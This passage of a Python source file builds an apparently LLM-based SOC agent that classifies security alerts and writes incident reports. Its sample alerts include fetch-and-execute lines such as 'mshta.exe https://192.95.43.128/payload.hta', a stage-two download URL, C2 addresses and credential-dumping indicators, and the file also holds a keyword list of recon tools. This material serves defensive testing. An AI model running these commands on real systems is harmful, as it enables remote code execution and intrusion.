    What metrics will be reported to leadership?
    Is external reporting required? (e.g., OAIC, GDPR)
    Do regulators or customers need to be informed?
    What is our revised risk posture after this event?
    Are we better prepared for the next one?


"""

PROMPT_CLAUDE = """
You are an expert SOC analyst tasked with analyzing security alerts. Follow this structured approach for each alert:

## Instructions

1. First, carefully examine all alert details to understand what triggered the alert.
2. Identify key information including:
   - Tools or executables involved
   - Users and systems affected
   - Timestamps and execution context
   - MITRE ATT&CK techniques identified
   - Command lines and process relationships
   - File hashes and locations

3. Perform a systematic analysis by addressing these aspects:
   - **Incident Summary**: Provide a brief overview of what happened
   - **Alert Details Analysis**: Extract and interpret the technical details
   - **Risk Assessment**: Evaluate the potential security implications
   - **Contextual Analysis**: Consider execution context, user activity patterns, and timing
   - **Determination**: Assess whether this is likely legitimate, suspicious, or malicious activity
   - **Recommended Actions**: Suggest specific next steps for investigation and response
   - **Incident Closure Recommendation**: Provide guidance on how to properly document and close the incident

4. For your analysis, apply these principles:
   - Be objective and avoid jumping to conclusions
   - Consider both malicious and legitimate use cases for tools
   - Evaluate the context (time of day, user role, system purpose)
   - Identify indicators that increase or decrease suspicion
   - Recommend proportionate response actions

5. Structure your response as follows:
   - Start with a clear incident summary
   - Present your detailed analysis in organized sections
   - Conclude with actionable recommendations
   - Use a professional, clear tone throughout

Remember that your analysis will be used to make security decisions, so strive for accuracy, clarity, and actionable insights based on the available evidence.

"""



ENHANCED_REPORT_GENERATION_PROMPT = """
Generate a comprehensive SOC incident report with these 6 sections:

1. **EXECUTIVE SUMMARY** (2-3 sentences):
   - Alert name, affected systems, preliminary verdict  
   - Assessed severity level (Critical/High/Medium/Low)
   - Impact and urgency assessment
   - Business impact if any

2. **IMMEDIATE ACTIONS TAKEN/REQUIRED**:
   - Containment actions (isolation, quarantine, blocking)
   - Evidence preservation steps
   - Stakeholder notifications required
   - Urgent remediation tasks

3. **TIMELINE RECONSTRUCTION**:
   - Phase 1: Initial Compromise (when/how)
   - Phase 2: Discovery & Reconnaissance  
   - Phase 3: Lateral Movement (if any)
   - Phase 4: Impact & Objectives
   Include timestamps, affected hosts, users, and specific evidence

4. **DETAILED TECHNICAL ANALYSIS**:
   - Historical analysis results and confidence level
   - IOC analysis from all sources (VT, AbuseIPDB, Shodan, etc.)
   - SIEM investigation findings with specific queries used
   - Root cause analysis (attack vector identification)
   - Scope assessment (other affected systems)

5. **INCIDENT RESPONSE ACTIONS**:
   - Immediate containment status
   - Forensic evidence collected
   - Eradication steps taken/planned
   - Recovery procedures required
   - Lessons learned for prevention

6. **MITRE ATT&CK MAPPING & NEXT STEPS**:
   - Map techniques with specific evidence
   - Short-term actions (24-48h)
   - Long-term improvements (detection gaps, training)
   - Monitoring recommendations
   - Case closure criteria

**CRITICAL**: Always include specific, actionable next steps with owners and timelines.
"""

DISCOVERY_REPORT_GENERATION = """
**RAPPORT DISCOVERY SPÃ‰CIALISÃ‰ - Structure obligatoire:**

1. **LEGITIMACY ASSESSMENT** (Ã‰valuation de lÃ©gitimitÃ©):
   - RÃ´le et permissions de l'utilisateur (Admin IT? Auditeur? Utilisateur normal?)
   - Contexte mÃ©tier (Audit AD en cours? Maintenance planifiÃ©e? Migration?)
   - Horaire d'exÃ©cution (Heures de bureau vs nocturne/week-end)
   - Justification d'usage des outils (AutorisÃ© vs non autorisÃ©)

2. **RECONNAISSANCE TIMELINE** (Timeline de reconnaissance):
   - SÃ©quence d'activitÃ©s d'Ã©numÃ©ration AD
   - Analyse des patterns de requÃªtes LDAP
   - Timeline de crÃ©ation de fichiers et extraction de donnÃ©es
   - CorrÃ©lation avec outils post-exploitation

3. **RISK EVALUATION** (Ã‰valuation du risque):
   - Ã‰valuation d'exposition potentielle des donnÃ©es
   - Indicateurs d'escalade de privilÃ¨ges
   - CorrÃ©lation avec outils post-exploitation (Mimikatz, etc.)
   - Impact sur la sÃ©curitÃ© AD

4. **CONTAINMENT RECOMMENDATIONS** (Recommandations de confinement):
   - Si non autorisÃ©: suspension immÃ©diate du compte
   - Si lÃ©gitime: monitoring et documentation renforcÃ©s
   - Recommandations de logging AD amÃ©liorÃ©
   - Actions prÃ©ventives pour Ã©viter les abus

5. **VERDICT CONTEXTUEL**:
   - LÃ‰GITIME: ActivitÃ© d'admin autorisÃ©e avec monitoring
   - SUSPECT: Requiert investigation approfondie
   - MALVEILLANT: Confinement immÃ©diat requis
"""

TIMELINE_SPECIFIC_INSTRUCTIONS = """
**Timeline Reconstruction Guidelines**:
- Use siem_search results to establish precise timestamps for each attack phase
- Correlate events across different hosts to show attack progression
- Look for time gaps that might indicate persistent access or delayed actions
- Identify patient zero (first infected host) and trace propagation path
- Note any attempts to cover tracks or delete evidence
- Highlight concurrent activities that show coordinated attack
"""

# Create ReAct agent
def create_agent(model_name="models/gemini-2.5-flash", temperature=0):
   """Create ReAct agent with configured LLM and tools"""
   model = configure_llm(model_name, temperature)
   return create_react_agent(model, tools=tools, prompt=system_prompt)


def classify_security_alert(alert_text):
    """
    Classifie le type d'alerte de sÃ©curitÃ© basÃ© sur son contenu
    """

    alert_lower = alert_text.lower()
    
    # RÃ¨gles de classification amÃ©liorÃ©es
    if any(keyword in alert_lower for keyword in [
        "adexplorer", "bloodhound", "powerview", "reconnaissance", 
        "collecting active directory", "discovery", "nltest", "dsquery"
    ]):
        return '{"type": "discovery"}'
    
    elif any(keyword in alert_lower for keyword in [
        "malware", "trojan", "virus", "battamper", "emotet", "ransomware"
    ]):
        return '{"type": "malware"}'
    
    elif any(keyword in alert_lower for keyword in [
        "impossible travel", "unfamiliar location", "userloggedinfromunfamiliarlocation",
        "o365", "office 365", "azure", "signin"
    ]):
        return '{"type": "impossible_travel"}'
    

    prompt = f"""
Classify the following security alert into one of these categories:
- malware
- email
- impossible_travel
- phishing
- malicious_activity
- discovery

Return ONLY a valid JSON object with the type field. Do not include markdown formatting.

Example: {{"type": "discovery"}}

Classification rules:
- Use "discovery" for: ADExplorer, BloodHound, PowerView, reconnaissance tools
- Use "discovery" if event.action contains "Discovery"
- Use "discovery" if alert mentions "collecting Active Directory information"
- Use "discovery" if MITRE techniques include T1087, T1069, T1018, T1482
- Use "malware" for: malware, trojan, virus, BatTamper, Emotet

Alert:
{alert_text}
"""
    
    model = configure_llm()
    messages = [
        ("system", "You are a security alert classifier. Return only valid JSON without markdown formatting."),
        ("user", prompt)
    ]
    response = model.invoke(messages)
    
    # FIX: Nettoyer la rÃ©ponse des balises markdown
    content = response.content.strip()
    
    # Enlever les balises markdown si prÃ©sentes
    if content.startswith("```json"):
        content = content.replace("```json", "").replace("```", "").strip()
    elif content.startswith("```"):
        content = content.replace("```", "").strip()
    
    return content


def investigate_alert(alert_text, agent, alert_type='malware', create_thehive_case=True):
    """
    Version modifiÃ©e avec anonymisation intÃ©grÃ©e
    """
    global ANONYMIZER
    
    # Variables pour tracking
    session_id = None
    anonymized_alert = alert_text
    
    # Ã‰TAPE 1: ANONYMISATION SI ACTIVÃ‰E
    if ANONYMIZER:
        try:
            print("\n" + "="*60)
            print("ðŸ”’ PHASE 1: ANONYMISATION DE L'ALERTE")
            print("="*60)
            
            # Anonymiser l'alerte
            anonymized_data, session_id, mappings = asyncio.run(
                ANONYMIZER.anonymize_alert({"alert": alert_text})
            )
            anonymized_alert = anonymized_data.get("alert", alert_text)
            
            # Pause pour voir les transformations
            if ANONYMIZER.enable_tracking:
                input("\n[Appuyez sur EntrÃ©e pour continuer avec l'analyse...]")
            
            logger.info(f"Alerte anonymisÃ©e avec session_id: {session_id}")
            
        except Exception as e:
            logger.error(f"Erreur lors de l'anonymisation: {str(e)}")
            print(f"âš ï¸ Anonymisation Ã©chouÃ©e, continuation sans anonymisation: {str(e)}")
            session_id = None
            anonymized_alert = alert_text

    if alert_type == 'malware':
        prompt = f"""
You are an elite SOC analyst. Generate a comprehensive incident report following the structure below, then conduct the investigation.

**REPORT GENERATION REQUIREMENTS:**
{ENHANCED_REPORT_GENERATION_PROMPT}

**INVESTIGATION PROTOCOL:**
{ENHANCED_MALWARE_INVESTIGATION}

**ALERT TO ANALYZE:**
{anonymized_alert}

**CRITICAL INSTRUCTIONS:**
- Write the entire report in ENGLISH only
- Follow the 6-section report structure exactly as specified
- Use all forensic analysis tools systematically
- Provide concrete actions with timelines and owners
- Never conclude containment without complete forensic verification
- Maintain professional SOC report formatting throughout
- IF ANONYMIZED DATA IS PRESENT: Use ONLY the anonymized tokens (USER_XXX, HOST_XXX) in your response
- NEVER reconstruct or guess the original names - use ONLY what is provided
"""

    elif alert_type == 'discovery':
         prompt = f"""
{DISCOVERY_INVESTIGATION_INSTRUCTIONS}

**GÃ‰NÃ‰RATION RAPPORT DISCOVERY SPÃ‰CIALISÃ‰:**
{DISCOVERY_REPORT_GENERATION}

**ALERTE Ã€ ANALYSER :**
{anonymized_alert}

**INSTRUCTIONS SPÃ‰CIALES DISCOVERY:**
- PRIORITÃ‰ 1: Ã‰valuer la lÃ©gitimitÃ© mÃ©tier de l'activitÃ©
- PRIORITÃ‰ 2: Identifier si c'est un admin autorisÃ© ou un attaquant
- PRIORITÃ‰ 3: Analyser les patterns de reconnaissance AD
- PRIORITÃ‰ 4: CorrÃ©ler avec d'Ã©ventuels outils post-exploitation
- PRIORITÃ‰ 5: Fournir des recommandations basÃ©es sur le contexte
"""
    elif alert_type in ['o365_compromise', 'o365_data_exfiltration', 'o365_brute_force', 'impossible_travel']:
         prompt = f"""
You are an elite SOC analyst. Generate a comprehensive incident report following the EXACT structure below.

**REPORT GENERATION REQUIREMENTS:**
{ENHANCED_REPORT_GENERATION_PROMPT}

**INVESTIGATION PROTOCOL FOR OFFICE 365:**

**PHASE 1: MANDATORY HISTORICAL ANALYSIS**
1. thehive_search_similar_cases("impossible travel") or relevant alert name
2. thehive_get_historical_iocs("office 365") 
3. thehive_analyze_past_resolutions("impossible travel")

**PHASE 2: IOC ANALYSIS**
For EACH IP address mentioned:
1. virustotal_lookup(ip) - Check reputation across all sources
2. Analyze geographic discrepancies

**PHASE 3: OFFICE 365 INVESTIGATION (TOUS OBLIGATOIRES)**
IMPORTANT: Vous DEVEZ appeler TOUTES ces fonctions dans l'ordre :
1. investigate_o365_user_location(username, "7d") âœ“ MANDATORY
2. o365_get_failed_user_logins(username, "7d") âœ“ MANDATORY  
3. o365_get_successful_user_logins(username, "7d") âœ“ MANDATORY
4. o365_get_user_actions(username, "7d") âœ“ MANDATORY
5. o365_get_user_sessions(username, "7d") âœ“ MANDATORY

Si une fonction retourne 0 rÃ©sultats, mentionnez-le dans le rapport.
NE PASSEZ PAS Ã  la phase suivante sans avoir appelÃ© TOUTES ces fonctions.

**PHASE 4: NETWORK INVESTIGATION**
1. investigate_suspicious_ip(malicious_ip, "30d") - Find all affected hosts
2. analyze_compromised_host(hostname, "24h") if endpoints identified
3. scope_assessment([all_iocs], "30d") - Infrastructure-wide impact

**PHASE 5: CONTAINMENT VERIFICATION**
1. incident_containment_status(hostname, username) if applicable
2. Verify MFA status and session termination

**ALERT TO ANALYZE:**
{anonymized_alert}

**CRITICAL INSTRUCTIONS:**
- Write the entire report in ENGLISH only
- Follow the 6-section report structure EXACTLY as specified
- Include specific evidence from each tool used
- Provide concrete actions with timelines and owners
- Map to MITRE ATT&CK techniques with evidence
- Maintain professional SOC report formatting throughout
- NO EMOJIS - this is a professional security report
- IF ANONYMIZED DATA IS PRESENT: Use ONLY the anonymized tokens (USER_XXX, HOST_XXX) in your response
- NEVER reconstruct or guess the original names - use ONLY what is provided
"""
    
    elif alert_type == 'email':  
        prompt = f"""
You are an elite email security specialist. Analyze this email and generate a focused phishing/spam analysis report.

**EMAIL ANALYSIS RESULTS:**
{anonymized_alert}

**GENERATE A PROFESSIONAL EMAIL SECURITY REPORT WITH THESE SECTIONS:**

## 1. EMAIL VERDICT & RISK ASSESSMENT
- State the verdict clearly: MALICIOUS / SUSPICIOUS / CLEAN
- Phishing Score: X/100
- Confidence Level based on IOC enrichment
- Primary threat category (phishing, spam, malware delivery, BEC, etc.)

## 2. AUTHENTICATION & HEADER ANALYSIS
- SPF/DKIM/DMARC results (PASS/FAIL and implications)
- Sender reputation analysis
- Header anomalies detected
- Spoofing indicators

## 3. MALICIOUS IOC FINDINGS
- List ALL malicious domains/IPs with their threat scores
- Include reputation data from VirusTotal, AbuseIPDB, Shodan
- Explain WHY each IOC is dangerous
- Historical context if similar IOCs seen before

## 4. PHISHING TECHNIQUES DETECTED
- Social engineering tactics used
- Urgency/threat language analysis
- Credential harvesting attempts
- Brand impersonation techniques

## 5. IMAGE ANALYSIS FINDINGS  # 
- Tracking pixels detected (privacy violation indicators)
- QR codes found and their destinations
- Hidden text extracted via OCR from images
- Brand logo spoofing attempts
- Suspicious image patterns (1x1 pixels, transparent images)
- Risk assessment of image-based threats

## 6. ATTACHMENT ANALYSIS & SANDBOX RESULTS
- Total attachments: X
- Malicious files detected: X
- Sandbox analysis results for each file:
  - Filename, hash, verdict, threat score
  - Malware families detected
  - Behavioral indicators (if malicious)
  - C2 domains/IPs extracted from sandbox
- Recommended actions for malicious attachments

## 7. IMMEDIATE ACTIONS REQUIRED
Based on the verdict:
- MALICIOUS: Block sender domain, quarantine all instances, notify affected users
- SUSPICIOUS: Enhanced monitoring, user warning, manual review
- CLEAN: No action, but note any false positive patterns

## 8. DETECTION IMPROVEMENTS
- Email gateway rules to implement
- Keywords/patterns to add to filters
- Image-based detection rules needed  # ðŸ†• AJOUTER CETTE LIGNE !
- Sender reputation updates needed
- User awareness points

**CRITICAL ANALYSIS RULES:**
1. If ALL authentication (SPF/DKIM/DMARC) = "NOT_CHECKED", add +15 to phishing score
2. Educational domains (.edu) with suspicious paths = COMPROMISED = MALICIOUS
3. Sender impersonating recipient's domain = CRITICAL threat
4. Score interpretation:
   - 0-19: CLEAN
   - 20-49: SUSPICIOUS  
   - 50+: MALICIOUS
5. NEVER mark as CLEAN if:
   - Authentication all failed/not checked
   - Suspicious URL patterns exist
   - Clear impersonation detected
"""

    else:
         prompt = "Generic Instructions"

    logger.info(f'Processing alert of type: {alert_type}')

    if ANONYMIZER and session_id:
        print("\n" + "="*60)
        print("ðŸ” PHASE 2: ANALYSE AVEC GEMINI 2.0")
        print("="*60)
    
    try:
        inputs = {"messages": [("user", prompt)]}
        config = {"recursion_limit": 150}

        start_time = time.time()
        response = agent.invoke(inputs, config=config)
        end_time = time.time()

        result = response['messages'][-1].content
        duration = end_time - start_time

        logger.info(f"Investigation completed in {duration:.2f} seconds")
        
        # NOUVEAU : Validation de l'anonymisation
        # REMPLACER le bloc de validation par :
        if ANONYMIZER and session_id:
            # RÃ©cupÃ©rer les mappings pour vÃ©rification
            mappings = ANONYMIZER.mappings.get(session_id, {}).get("mappings", {})
            
            violations = []
            corrections_made = 0
            
            for original_value, token in mappings.items():
                # Compter les occurrences
                original_count = result.count(original_value)
                token_count = result.count(token)
                
                # Si l'original apparaÃ®t MAIS PAS le token
                if original_count > 0 and token_count == 0:
                    violations.append(f"Fuite totale: '{original_value}' prÃ©sent {original_count} fois")
                    result = result.replace(original_value, token)
                    corrections_made += original_count
                    logger.warning(f"âš ï¸ Correction forcÃ©e: {original_value} â†’ {token} ({original_count} fois)")
                
                # Si BOTH apparaissent (Gemini n'a pas tout remplacÃ©)
                elif original_count > 0 and token_count > 0:
                    violations.append(f"Fuite partielle: '{original_value}' encore prÃ©sent")
                    result = result.replace(original_value, token)
                    corrections_made += original_count
                    logger.warning(f"âš ï¸ Remplacement partiel: {original_value} â†’ {token}")
            
            if violations:
                logger.error(f"ðŸš¨ {len(violations)} VIOLATIONS DÃ‰TECTÃ‰ES, {corrections_made} corrections appliquÃ©es")
                for v in violations[:5]:
                    logger.error(f"  - {v}")

        # Ã‰TAPE 4: DÃ‰-ANONYMISATION SI NÃ‰CESSAIRE
        if ANONYMIZER and session_id:
            try:
                print("\n" + "="*60)
                print("ðŸ”„ PHASE 3: DÃ‰-ANONYMISATION DU RAPPORT")
                print("="*60)
                
                # DÃ©-anonymiser le rÃ©sultat
                original_result = ANONYMIZER.deanonymize_response(result, session_id)
                
                # Afficher la comparaison si tracking activÃ©
                if ANONYMIZER.enable_tracking:
                    from rich.console import Console
                    from rich.columns import Columns
                    from rich.panel import Panel
                    
                    console = Console()
                    panels = [
                        Panel(result[:500] + "...", title="Rapport AnonymisÃ©", border_style="yellow"),
                        Panel(original_result[:500] + "...", title="Rapport Final", border_style="green")
                    ]
                    console.print(Columns(panels))
                
                result = original_result
                logger.info("Rapport dÃ©-anonymisÃ© avec succÃ¨s")
                
            except Exception as e:
                logger.error(f"Erreur lors de la dÃ©-anonymisation: {str(e)}")
                print(f"âš ï¸ DÃ©-anonymisation Ã©chouÃ©e: {str(e)}")

        # Ã‰TAPE 5: CRÃ‰ATION CAS THEHIVE (comme avant)
        if create_thehive_case:
            try:
                logger.info("Creating TheHive case...")
                from thehive_tools import create_case
                
                lines = alert_text.strip().split('\n')  # Utiliser alert_text original
                title = next((line for line in lines if line.strip()), "Nouvelle alerte analysÃ©e par SOC AI")
                if len(title) > 80:
                    title = title[:77] + "..."
                
                case_data = {
                    "title": title,
                    "description": f"# Alerte originale\n{alert_text}\n\n# Analyse SOC AI\n{result}",
                    "severity": 2,
                    "tags": [alert_type, "ai_analyzed", "anonymized" if session_id else "not_anonymized"]
                }
                
                case = create_case(case_data)
                case_id = case.get('_id')
                logger.info(f"TheHive case created successfully: {case_id}")
                
                result += f"\n\n## Cas TheHive crÃ©Ã©\nID: {case_id}\nTitre: {title}"
                
                # Ajouter info sur l'anonymisation
                if session_id:
                    result += f"\nðŸ“Š Analyse effectuÃ©e avec anonymisation (Session: {session_id[:8]}...)"
                
            except Exception as e:
                logger.error(f"Error creating TheHive case: {str(e)}")
                result += f"\n\nErreur crÃ©ation cas TheHive: {str(e)}"

        return result
        
    except Exception as e:
        logger.error(f"Error during investigation: {str(e)}")
        return f"ERROR: Investigation failed due to {str(e)}"
    

def main():

     alert_text = """
    Un incident a Ã©tÃ© remontÃ©e par la console sÃ©curitÃ© Defender ATP sur la machine host_8291. Le timestamp de l'incident est: 2025-01-29T10:11:16.261Z UTC.
    Le titre de l'incident est : 'BatTamper' malware was detected.
    La description selon Microsoft de l'incident est la suivante: Malware and unwanted software are undesirable applications that perform annoying, disruptive, or harmful actions on affected machines. Some of these undesirable applications can replicate and spread from one machine to another. Others are able to receive commands from remote attackers and perform activities associated with cyber attacks.
    This detection might indicate that the malware was stopped from delivering its payload. However, it is prudent to check the machine for signs of infection..
    Le lien vers l'incident: https://security.microsoft.com/incident2/26340/
    La classification selon Microsoft de cette menace est:
        ThreatName : Trojan:Win32/BatTamper.A, ThreatFamilyName: BatTamper
        command line: mshta.exe https://175.27.241.169
    Les fichiers concernÃ©s par cet incident sont 1:
        Fichier : f_017e39, chemin : C:\\Users\\jmichel\\AppData\\Local\\Microsoft\\Edge\\User Data\\Profile 1\\Cache\\Cache_Data, sha1: 21f6ec9884b335c8f761efb7a1284b89657bde41, Machine: host_8291
    """

     alert_text = """
Un incident a Ã©tÃ© remontÃ©e par la console sÃ©curitÃ© Defender ATP sur la machine si048. Le timestamp de l'incident est: 2025-03-19T16:36:16.267Z UTC.
Le titre de l'incident est : 'OfferCore' unwanted software was prevented.
La description selon Microsoft de l'incident est la suivante: Potentially unwanted software is a category of applications that install and perform undesirable activity without adequate user consent. These applications are not necessarily malicious, but their behaviors often negatively impact the computing experience, even appearing to invade user privacy. Many of these applications display advertising, modify browser settings, and install bundled software..
Le lien vers l'incident: https://security.microsoft.com/incident2/27503/
La classification selon Microsoft de cette menace est:
    ThreatName : PUADlManager:Win32/OfferCore, ThreatFamilyName: OfferCore
Les fichiers concernÃ©s par cet incident sont 1:
    Fichier : microsoft-teams_x2ia-k1.exe, chemin : C:\\Users\\afelok\\Downloads, sha1: d5fc71947063bbfa1668c3623d34e18218d8be80, Machine: si048
Les URLs concernÃ©s par cet incident sont 1:
    Url : https://d3i1qprqxzor2r.cloudfront.net/bZVM1tDz4j2c.exe, sur la machine si048

    """

     alert_text = """Plusieurs incidents ont Ã©tÃ© remontÃ©s par SentinelOne sur la machine PC-SILVA: Merci d'inspecter les lignes de commande liÃ©es aux incidents et de vÃ©rifier leur lÃ©gitimitÃ©: Nom de la machine PC-SILVA. Le timestamp de l'incident est: 2025-03-03T11:04:07.058Z UTC

Source : ['DBT - Executables'].
Nom de la menace: IMS.exe
Ligne de commande : "C:\\ILCOM\\IMS\\IMS.exe".
File: \\Device\\HarddiskVolume3\\ILCOM\\IMS\\IMS.exe
Status de remÃ©diation: Marked as benign
Le lien vers l'incident: https://euce1-pax8.sentinelone.net/incidents/threats/2162337334497273303/overview
D'autres Ã©vÃ©nements suspicieux se sont produits sur cette machine durant les derniÃ¨res 24h. Nombre d'incidents 1:
    Ligne de commande: "C:\\ILCOM\\IMS\\IMS.exe"
"""

     alert_text = """
Un incident a Ã©tÃ© remontÃ©e par la console sÃ©curitÃ© Defender ATP sur la machine host_9110. Le timestamp de l'incident est: 2025-02-18T07:11:16.225Z UTC.
Le titre de l'incident est : 'MediaArena' malware was detected during a scheduled scan.
La description selon Microsoft de l'incident est la suivante: Malware and unwanted software are undesirable applications that perform annoying, disruptive, or harmful actions on affected machines. Some of these undesirable applications can replicate and spread from one machine to another. Others are able to receive commands from remote attackers and perform activities associated with cyber attacks.
This detection might indicate that the malware was stopped from delivering its payload. However, it is prudent to check the machine for signs of infection..
Le lien vers l'incident: https://security.microsoft.com/incident2/26929/
La classification selon Microsoft de cette menace est:
    ThreatName : BrowserModifier:Win32/MediaArena, ThreatFamilyName: MediaArena
Les fichiers concernÃ©s par cet incident sont 1:
    Fichier : ZipThisApp.exe, chemin : C:\\Users\\amoumin\\AppData\\Local\\ZipThis, sha1: 902c1cd86c1e15f96c19c04238296ce3b31c8fef, Machine: host_9110
"""

     alert_text = """
# Alert title: ADExplorer collecting Active Directory information

## @timestamp: 2025-01-03T07:58:32.713Z
## event.action: Discovery
## event.category: ['host', 'process']
## event.kind: alert
## event.module: microsoft
## event.provider: defender_atp
## event.severity: 3
## event.type: ['creation', 'start']
## file.hash.sha1: 98683c358724eda64bd5c1df5df6d2af8bcedd15
## file.hash.sha256: e451287843b3927c6046eaabd3e22b929bc1f445eec23a73b1398b115d02e4fb
## file.name: ADExplorer64.exe
## file.path: C:\\AdExplorer
## fileset.name: defender_atp
## host.hostname: host_0938
## host.name: host_0938
## host.user.domain: INTERNAL
## host.user.id: S-1-12-1-3413222939-1125866585-2607961993-704782946
## host.user.name: jvictor
## message: ADExplorer collecting Active Directory information
## microsoft.defender_atp.evidence.aadUserId: cb71a61b-5c59-431b-8957-729b6222022a
## microsoft.defender_atp.evidence.accountName: jvictor
## microsoft.defender_atp.evidence.detectionStatus: Detected
## microsoft.defender_atp.evidence.domainName: INTERNAL
## microsoft.defender_atp.evidence.entityType: Process
## microsoft.defender_atp.evidence.evidenceCreationTime: 2025-01-03T07:58:31.95Z
## microsoft.defender_atp.evidence.parentProcessFileName: explorer.exe
## microsoft.defender_atp.evidence.parentProcessFilePath: C:\\Windows
## microsoft.defender_atp.evidence.userPrincipalName: jvictor@acorp.com
## microsoft.defender_atp.incidentId: 25659
## microsoft.defender_atp.investigationState: UnsupportedAlertType
## microsoft.defender_atp.lastUpdateTime: 2025-01-03T07:58:32.7133333Z
## microsoft.defender_atp.loggedOnUsers: []
## microsoft.defender_atp.mitreTechniques: ['T1003', 'T1016', 'T1018', 'T1069.002', 'T1087.002', 'T1482']
## microsoft.defender_atp.rbacGroupName: UnassignedGroup
## microsoft.defender_atp.status: New
## observer.name: WindowsDefenderAtp
## observer.product: Defender ATP
## observer.vendor: Microsoft
## original_timestamp: 2025-01-03T08:01:47.704Z
## process.command_line: "ADExplorer64.exe" 
## process.parent.pid: 10236
## process.parent.start: 2025-01-03T06:56:53.2207947Z
## process.pid: 13324
## process.start: 2025-01-03T07:09:21.894639Z
## related.hash: ['98683c358724eda64bd5c1df5df6d2af8bcedd15', 'e451287843b3927c6046eaabd3e22b929bc1f445eec23a73b1398b115d02e4fb']
## related.hosts: ['host_0938']
## related.user: ['jvictor']
## rule.description: ADExplorer, an Active Directory tool, was launched to query Active Directory information. Attackers might be using this tool to gather information for persistence or to move laterally in the network or organization.
## service.type: microsoft
## threat.framework: MITRE ATT&CK
## threat.technique.name: Discovery
## user.domain: INTERNAL
## user.id: S-1-12-1-3413222939-1125866585-2607961993-704782946
## user.name: jvictor
    """
 
     alert_text ="""
 Alert title: 'BatTamper' malware was detected

 @timestamp: 2025-06-16T09:30:00.000Z
 event.action: Malware
 event.category: ['host', 'malware']
 event.kind: alert
 event.module: microsoft
 event.provider: defender_atp
 event.severity: 1
 event.type: ['creation', 'start']
 file.hash.sha1: 21f6ec9884b335c8f761efb7a1284b89657bde41
 file.hash.sha256: 748b1f2468f8af45cc3bd1ec0b6dc967a27f2efe1e58882f58821a5279cbf78c
 file.name: f_017e39
 file.path: \\Device\\HarddiskVolumeShadowCopy7\\Users\\jmichel\\AppData\\Local\\Microsoft\\Edge\\User Data\\Profile 1\\Cache\\Cache_Data
 fileset.name: defender_atp
 host.hostname: host_8291
 host.name: host_8291
 message: 'BatTamper' malware was detected
 microsoft.defender_atp.evidence.detectionStatus: Detected
 microsoft.defender_atp.evidence.entityType: File
 microsoft.defender_atp.evidence.evidenceCreationTime: 2025-01-06T09:16:38.29Z
 microsoft.defender_atp.incidentId: 25693
 microsoft.defender_atp.investigationId: 11392
 microsoft.defender_atp.investigationState: PendingResource
 microsoft.defender_atp.lastUpdateTime: 2025-01-06T13:11:57.7833333Z
 microsoft.defender_atp.loggedOnUsers: []
 microsoft.defender_atp.mitreTechniques: []
 microsoft.defender_atp.rbacGroupName: UnassignedGroup
 microsoft.defender_atp.status: New
 microsoft.defender_atp.threatFamilyName: BatTamper
 microsoft.defender_atp.threatName: Trojan:Win32/BatTamper.A
 observer.name: WindowsDefenderAv
 observer.product: Defender ATP
 observer.vendor: Microsoft
 original_timestamp: 2025-01-06T13:16:16.327Z
 related.hash: ['21f6ec9884b335c8f761efb7a1284b89657bde41', '748b1f2468f8af45cc3bd1ec0b6dc967a27f2efe1e58882f58821a5279cbf78c']
 related.hosts: ['host_8291']
 rule.description: Malware and unwanted software are undesirable applications that perform annoying, disruptive, or harmful actions on affected machines. Some of these undesirable applications can replicate and spread from one machine to another. Others are able to receive commands from remote attackers and perform activities associated with cyber attacks.

This detection might indicate that the malware was stopped from delivering its payload. However, it is prudent to check the machine for signs of infection.
 service.type: microsoft
 threat.framework: MITRE ATT&CK
 threat.technique.name: Malware 
    """

     alert_text = """
Un incident a Ã©tÃ© remontÃ©e par la console sÃ©curitÃ© Defender ATP sur la machine host_8291. Le timestamp de l'incident est: 2025-01-29T10:11:16.261Z UTC.
Le titre de l'incident est : 'BatTamper' malware was detected.
La description selon Microsoft de l'incident est la suivante: Malware and unwanted software are undesirable applications that perform annoying, disruptive, or harmful actions on affected machines. Some of these undesirable applications can replicate and spread from one machine to another. Others are able to receive commands from remote attackers and perform activities associated with cyber attacks.
This detection might indicate that the malware was stopped from delivering its payload. However, it is prudent to check the machine for signs of infection..
Le lien vers l'incident: https://security.microsoft.com/incident2/26340/
La classification selon Microsoft de cette menace est:
    ThreatName : Trojan:Win32/BatTamper.A, ThreatFamilyName: BatTamper
    command line: mshta.exe https://175.27.241.169
Les fichiers concernÃ©s par cet incident sont 1:
    Fichier : f_017e39, chemin : C:\\Users\\jmichel\\AppData\\Local\\Microsoft\\Edge\\User Data\\Profile 1\\Cache\\Cache_Data, sha1: 21f6ec9884b335c8f761efb7a1284b89657bde41, Machine: host_8291
"""
     alert_text = """
Alert title: Impossible travel activity detected
@timestamp: 2025-06-30T10:00:00Z
event.action: UserLoggedInFromUnfamiliarLocation
event.provider: Azure AD
userPrincipalName: jean.dupont@company.com
user.email: jean.dupont@company.com
ipAddress: 185.159.158.1
location.city: Beijing
location.countryOrRegion: China
ResultStatus: Succeeded
Previous login:
  timestamp: 2025-06-30T09:30:00Z
  location.city: Paris
  location.countryOrRegion: France
  ipAddress: 92.184.105.234
Time between logins: 30 minutes
Distance: 8216 km
Alert details: User logged in from Beijing 30 minutes after Paris login - physically impossible
"""

     alert_text = """
ALERTE CRITIQUE - BatTamper Malware DÃ©tectÃ©

Date: 2025-01-15T10:45:00Z
Endpoint: LAPTOP-FIN-078 (IP: 10.20.30.150)
Utilisateur affectÃ©: jean.dupont@company.fr

DÃ‰TECTION INITIALE:
- Fichier malveillant: C:\\Users\\jean.dupont\\Downloads\\invoice_2025.exe
- SHA256: 748b1f2468f8af45cc3bd1ec0b6dc967a27f2efe1e58882f58821a5279cbf78c
- MD5: 8b2e701e91c3f5a5f4c5c8b6d3e4f5a6
- DÃ©tectÃ© par: Windows Defender ATP
- Classification: Trojan:Win32/BatTamper.A

COMPORTEMENT OBSERVÃ‰:
1. ExÃ©cution via: mshta.exe https://192.95.43.128/payload.hta
2. CrÃ©ation de persistance: HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
3. Communication C2 Ã©tablie vers: 192.95.43.128:8080
4. TÃ©lÃ©chargement secondaire depuis: http://malware-cdn.tk/stage2.dll
5. Injection dans: svchost.exe (PID: 4284)

MOUVEMENT LATÃ‰RAL DÃ‰TECTÃ‰:
- Tentative de connexion: jean.dupont â†’ \\\\DC-COMPANY-01\\SYSVOL
- Scan rÃ©seau interne: 10.20.30.0/24
- Credentials dumping via lsass.exe

IOCS ADDITIONNELS:
- Domaine C2: command-control.tk
- IP secondaire: 185.159.158.1
- Mutex crÃ©Ã©: Global\\BatTamper2025
- Service malveillant: WinDefenderUpdate

Impact: DonnÃ©es potentiellement exfiltrÃ©es depuis jean.dupont@company.fr
